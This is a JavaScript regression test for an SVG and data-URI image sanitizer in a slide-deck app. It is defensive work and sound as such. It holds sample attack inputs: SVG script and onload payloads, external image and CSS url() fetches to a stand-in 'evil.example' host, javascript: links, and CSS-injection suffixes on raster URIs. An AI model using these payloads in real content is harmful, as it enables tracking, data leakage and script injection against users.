/**
 * Inline data: image sanitization regression test (CI-gated).
 *
 * Covers sanitizeImageDataUri (v12.63), used for the image-block src, slide
 * background image, and branding logo. The risk: a data:image/svg+xml URI is
 * LIVE SVG reaching an <img src> without the sanitizer the svg block applies,
 * so a deck SVG's external <image>/<style url()>/<script> could fire outside a
 * sandboxing browser. This loads the REAL functions from part-imports.jsx and
 * asserts: raster types pass through, SVG data: URIs are routed through
 * sanitizeSvgMarkup (external refs / script / handlers stripped), and non-image
 * data: types are dropped.
 *
 * Usage: node tests/test_data_image_uri.cjs  (exit 0 = pass, 1 = fail)
 */
const fs = require("fs");
const path = require("path");
const vm = require("vm");

let JSDOM;
try { JSDOM = require("jsdom").JSDOM; }
catch (e) {
  try { JSDOM = require("/tmp/node_modules/jsdom").JSDOM; }
  catch (_) { console.error("jsdom not installed. CI installs it; locally run: npm i jsdom"); process.exit(2); }
}

const REPO = path.resolve(__dirname, "..");
const SRC = path.join(REPO, "src/parts/part-imports.jsx");
const source = fs.readFileSync(SRC, "utf8");

// Every helper sanitizeSvgMarkup closes over must be listed here. A missing one
// throws inside its own try/catch and turns the sanitizer into a constant "" —
// which passes every negative assertion vacuously. The "benign svg survives"
// positive control below is what makes that failure visible; keep it.
const grabs = {
  scheme:   source.match(/const CSS_FETCH_SCHEME = .+;/),
  allowed:  source.match(/const SVG_ALLOWED_TAGS = new Set\(\[[\s\S]*?\]\);/),
  allowedAttrs: source.match(/const SVG_ALLOWED_ATTRS = new Set\(\[[\s\S]*?\]\);/),
  sanitizeUrl: source.match(/function sanitizeUrl\(url[\s\S]*?\n\}/),
  refAttrs: source.match(/const SVG_URL_REF_ATTRS = new Set\(\[[\s\S]*?\]\);/),
  styleProps: source.match(/const SVG_STYLE_PROPS = new Set\(\[[\s\S]*?\]\);/),
  valueFns: source.match(/const SVG_VALUE_FNS = new Set\(\[[\s\S]*?\]\);/),
  paintKey: source.match(/const CSS_PAINT_KEY = .+;/),
  keyStem: source.match(/const cssKeyStem = .+;/),
  isSafe:   source.match(/function isSvgStyleSafe\(css\) \{[\s\S]*?\n\}/),
  rootBlocked: source.match(/const SVG_ROOT_BLOCKED = new Set\(\[[\s\S]*?\]\);/),
  isInlineSafe: source.match(/function isSvgInlineStyleSafe\(css[\s\S]*?\n\}/),
  svg:      source.match(/function sanitizeSvgMarkup\(raw\) \{[\s\S]*?\n\}/),
  raster:   source.match(/const SAFE_RASTER_DATA_IMAGE = \/.*?\/i;/),
  dataUri:  source.match(/function sanitizeImageDataUri\(s\) \{[\s\S]*?\n\}/),
};
// EXACTLY ONE definition each, not the first match: a decoy copy anywhere above
// the real one (even inside a comment) would otherwise be the thing under test.
// Mirrors extractOne in tests/test_svg_mxss.cjs.
for (const [k, re] of Object.entries({
  scheme: /const CSS_FETCH_SCHEME = .+;/g, allowed: /const SVG_ALLOWED_TAGS = new Set\(\[[\s\S]*?\]\);/g,
  allowedAttrs: /const SVG_ALLOWED_ATTRS = new Set\(\[[\s\S]*?\]\);/g,
  sanitizeUrl: /function sanitizeUrl\(url[\s\S]*?\n\}/g,
  refAttrs: /const SVG_URL_REF_ATTRS = new Set\(\[[\s\S]*?\]\);/g, styleProps: /const SVG_STYLE_PROPS = new Set\(\[[\s\S]*?\]\);/g, valueFns: /const SVG_VALUE_FNS = new Set\(\[[\s\S]*?\]\);/g,
  paintKey: /const CSS_PAINT_KEY = .+;/g, keyStem: /const cssKeyStem = .+;/g,
  isSafe: /function isSvgStyleSafe\(css\) \{[\s\S]*?\n\}/g, rootBlocked: /const SVG_ROOT_BLOCKED = new Set\(\[[\s\S]*?\]\);/g, isInlineSafe: /function isSvgInlineStyleSafe\(css[\s\S]*?\n\}/g,
  svg: /function sanitizeSvgMarkup\(raw\) \{[\s\S]*?\n\}/g, raster: /const SAFE_RASTER_DATA_IMAGE = \/.*?\/i;/g,
  dataUri: /function sanitizeImageDataUri\(s\) \{[\s\S]*?\n\}/g,
})) {
  const all = source.match(re);
  if (all && all.length > 1) {
    console.error(`FAIL: ${all.length} definitions of '${k}' found (decoy/duplicate?) — the first would be tested instead of the real one.`);
    process.exit(3);
  }
}
for (const [k, v] of Object.entries(grabs)) {
  // Exit 3, NOT the jsdom-missing "skip" code 2: test_vela.py maps 2 to SKIP, so a
  // cosmetic reshape of a sanitizer construct would silently delete this whole
  // suite while CI stayed green. A missing construct is a failure. (Mirrors the
  // same reasoning in test_svg_mxss.cjs's extractOne.)
  if (!v) { console.error(`FAIL: could not locate '${k}' in source. Check regexes.`); process.exit(3); }
}

const dom = new JSDOM("<!DOCTYPE html><html><body></body></html>");
const sandbox = {
  DOMParser: dom.window.DOMParser,
  document: dom.window.document,
  window: dom.window,
  URL,
  console,
  atob: (b) => Buffer.from(b, "base64").toString("binary"),
  module: { exports: {} },
};
vm.createContext(sandbox);
vm.runInContext(`
${grabs.scheme[0]}
${grabs.allowed[0]}
${grabs.allowedAttrs[0]}
${grabs.sanitizeUrl[0]}
${grabs.refAttrs[0]}
${grabs.styleProps[0]}
${grabs.valueFns[0]}
${grabs.paintKey[0]}
${grabs.keyStem[0]}
${grabs.isSafe[0]}
${grabs.rootBlocked[0]}
${grabs.isInlineSafe[0]}
${grabs.svg[0]}
${grabs.raster[0]}
${grabs.dataUri[0]}
module.exports = { sanitizeImageDataUri };
`, sandbox);
const { sanitizeImageDataUri } = sandbox.module.exports;

let passed = 0, failed = 0;
function check(name, cond) {
  if (cond) { passed++; }
  else { failed++; console.error(`  ✗ ${name}`); }
}
// decode the svg payload back to markup for inspection
function decoded(uri) {
  const pre = "data:image/svg+xml,";
  if (typeof uri !== "string" || !uri.startsWith(pre)) return "";
  try { return decodeURIComponent(uri.slice(pre.length)); } catch (_) { return ""; }
}

const PNG = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";

// raster passthrough
check("raster png passes through unchanged", sanitizeImageDataUri(PNG) === PNG);
check("raster jpeg passes through", sanitizeImageDataUri("data:image/jpeg;base64,/9j/xx").startsWith("data:image/jpeg"));

// non-image data: types dropped
check("data:text/html dropped", sanitizeImageDataUri("data:text/html,<script>alert(1)</script>") === "");
check("data:application/javascript dropped", sanitizeImageDataUri("data:application/javascript,alert(1)") === "");
check("non-data string dropped", sanitizeImageDataUri("https://evil/x.png") === "");
check("empty dropped", sanitizeImageDataUri("") === "");

// svg data: URI routed through sanitizeSvgMarkup
const extImg = "data:image/svg+xml," + encodeURIComponent(
  "<svg xmlns='http://www.w3.org/2000/svg'><image href='https://evil.example/track.gif?d=stolen'/></svg>");
const r1 = sanitizeImageDataUri(extImg);
check("svg external <image href> -> still a data:image/svg+xml", r1.startsWith("data:image/svg+xml,"));
check("svg external <image href> -> external host stripped", r1 !== "" && !decoded(r1).includes("evil.example"));

const scriptSvg = "data:image/svg+xml," + encodeURIComponent(
  "<svg xmlns='http://www.w3.org/2000/svg'><script>fetch('https://evil.example')</script><rect width='1' height='1'/></svg>");
const r2 = sanitizeImageDataUri(scriptSvg);
check("svg <script> stripped", r2 !== "" && !decoded(r2).toLowerCase().includes("<script"));

const onloadSvg = "data:image/svg+xml," + encodeURIComponent(
  "<svg xmlns='http://www.w3.org/2000/svg' onload='fetch(1)'><rect onload='x()' width='1' height='1'/></svg>");
const r3 = sanitizeImageDataUri(onloadSvg);
check("svg event handlers stripped", r3 !== "" && !decoded(r3).toLowerCase().includes("onload"));

const styleSvg = "data:image/svg+xml," + encodeURIComponent(
  "<svg xmlns='http://www.w3.org/2000/svg'><style>rect{fill:url('https://evil.example/x')}</style><rect width='1' height='1'/></svg>");
const r4 = sanitizeImageDataUri(styleSvg);
// `r4 !== ""` matters: without it this passes against a sanitizer that returns
// "" for everything, which is exactly the vacuous-pass mode the header warns of.
check("svg <style> external url() stripped", r4 !== "" && !decoded(r4).includes("evil.example"));

// The INLINE-STYLE path specifically. Without a style-bearing probe, dropping
// SVG_STYLE_PROPS or isSvgInlineStyleSafe from the extraction preamble leaves the
// sanitizer dead only for style-carrying decks — which nothing else here exercises,
// so the suite stayed green. This probe closes that: it asserts a benign inline
// style SURVIVES (liveness of the inline gate) and a fetching one does not.
const styleAttrSvg = "data:image/svg+xml," + encodeURIComponent(
  "<svg xmlns='http://www.w3.org/2000/svg'><rect width='8' height='8' style='fill:#3b82f6;stroke-width:2'/></svg>");
const r4b = sanitizeImageDataUri(styleAttrSvg);
check("benign inline style survives (inline-style gate is live)",
  r4b !== "" && decoded(r4b).includes("fill:#3b82f6") && decoded(r4b).includes("stroke-width:2"));
const styleAttrBad = "data:image/svg+xml," + encodeURIComponent(
  "<svg xmlns='http://www.w3.org/2000/svg'><rect width='8' height='8' style=\'background-image:url(https://evil.example/x)\'/></svg>");
const r4c = sanitizeImageDataUri(styleAttrBad);
check("inline style with a fetching property stripped",
  r4c !== "" && !decoded(r4c).includes("evil.example") && decoded(r4c).includes("rect"));

// base64-encoded svg path also sanitized
const b64 = "data:image/svg+xml;base64," + Buffer.from(
  "<svg xmlns='http://www.w3.org/2000/svg'><image href='https://evil.example/x'/></svg>").toString("base64");
const r5 = sanitizeImageDataUri(b64);
check("base64 svg external ref stripped", r5 !== "" && !decoded(r5).includes("evil.example"));

// benign svg survives
const benign = "data:image/svg+xml," + encodeURIComponent(
  "<svg xmlns='http://www.w3.org/2000/svg'><rect x='1' y='1' width='8' height='8' fill='#3b82f6'/></svg>");
const r6 = sanitizeImageDataUri(benign);
check("benign svg survives", r6.startsWith("data:image/svg+xml,") && decoded(r6).includes("rect"));
// v13.95: the SVG anchor gate calls sanitizeUrl. This positive control fails if
// the harness lacks that dependency (the sanitizer would then return "" for
// every anchor, and a negative assertion on an anchor would pass for the wrong
// reason).
const linked = sanitizeImageDataUri("data:image/svg+xml," + encodeURIComponent(
  "<svg xmlns='http://www.w3.org/2000/svg'><a href='https://example.com/doc'><rect width='1' height='1'/></a></svg>"));
check("svg with an allowed external link survives, link kept", decoded(linked).includes('href="https://example.com/doc"'));
const jsLink = sanitizeImageDataUri("data:image/svg+xml," + encodeURIComponent(
  "<svg xmlns='http://www.w3.org/2000/svg'><a href='javascript:void 0'><rect width='1' height='1'/></a></svg>"));
check("svg with a script link: image kept, link dropped", decoded(jsLink).includes("<rect") && !/href/.test(decoded(jsLink)));

// v13.95: work bounds hold on this path too (it has no caller-side slice). An
// SVG above the bounds is dropped (fail closed); a large raster image is not
// affected. (Time is measured in the real browser by the UI suite, not here:
// jsdom's own parser is slow on wide elements.)
{
  const svgUri = (inner) => "data:image/svg+xml," + encodeURIComponent(`<svg xmlns='http://www.w3.org/2000/svg'>${inner}<rect width='1' height='1'/></svg>`);
  const wide = sanitizeImageDataUri(svgUri(`<g ${Array.from({ length: 2000 }, (_, i) => `j${i}='x'`).join(" ")}><circle id='inside' r='1'/></g>`));
  const b64 = "data:image/svg+xml;base64," + Buffer.from(`<svg xmlns='http://www.w3.org/2000/svg'><text>${"a".repeat(1000001)}</text></svg>`).toString("base64");
  const longB64 = sanitizeImageDataUri(b64);
  const longPct = sanitizeImageDataUri(svgUri(`<text>${"a".repeat(1000001)}</text>`));
  check("svg element above the attribute bound is dropped, rest of the image kept", decoded(wide).includes("<rect") && !decoded(wide).includes("inside"));
  check("svg above the length bound is dropped (base64 form)", longB64 === "");
  check("svg above the length bound is dropped (percent-encoded form)", longPct === "");
  const bigPng = "data:image/png;base64," + "A".repeat(3 * 1024 * 1024);
  check("a 3 MB raster data URI still passes unchanged", sanitizeImageDataUri(bigPng) === bigPng);
}

// v12.65: raster branch is END-ANCHORED. A value with a valid raster prefix but
// trailing bytes (previously returned verbatim, then broke out of an unquoted CSS
// url() at a background sink) must now be dropped; clean base64 still passes.
check("raster prefix + trailing suffix dropped", sanitizeImageDataUri(PNG + ") , url(https://evil.example/x)") === "");
check("raster prefix + style-injection suffix dropped", sanitizeImageDataUri(PNG + ";background:url(https://evil.example)") === "");
check("raster prefix + 2nd-layer suffix (gif) dropped", sanitizeImageDataUri("data:image/gif;base64,R0lGODlhAQABAAAAACw=) , url(https://evil.example)") === "");
check("non-base64 bare-comma raster form dropped", sanitizeImageDataUri("data:image/png,whatever") === "");
check("clean raster still passes unchanged (end-anchored)", sanitizeImageDataUri(PNG) === PNG);

console.log(`  ${passed} passed, ${failed} failed`);
process.exit(failed === 0 ? 0 : 1);
